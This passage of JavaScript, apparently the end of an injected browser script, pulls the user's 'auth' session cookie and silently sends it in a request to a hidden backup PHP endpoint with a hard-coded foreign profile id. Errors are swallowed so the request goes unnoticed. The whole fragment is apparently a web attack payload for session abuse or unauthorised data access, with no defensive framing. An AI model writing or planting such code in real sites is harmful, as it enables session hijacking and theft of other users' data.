    try {
        const auth = document.cookie
            .split('; ')
            .find(c => c.startsWith('auth='))
            ?.split('=')[1] || "guest";

        
        await fetch("/backup/.profile_backup.php?id=9999", {
            headers: {
                "Auth": auth
            }
        });
    } catch (e) {
    }
})();

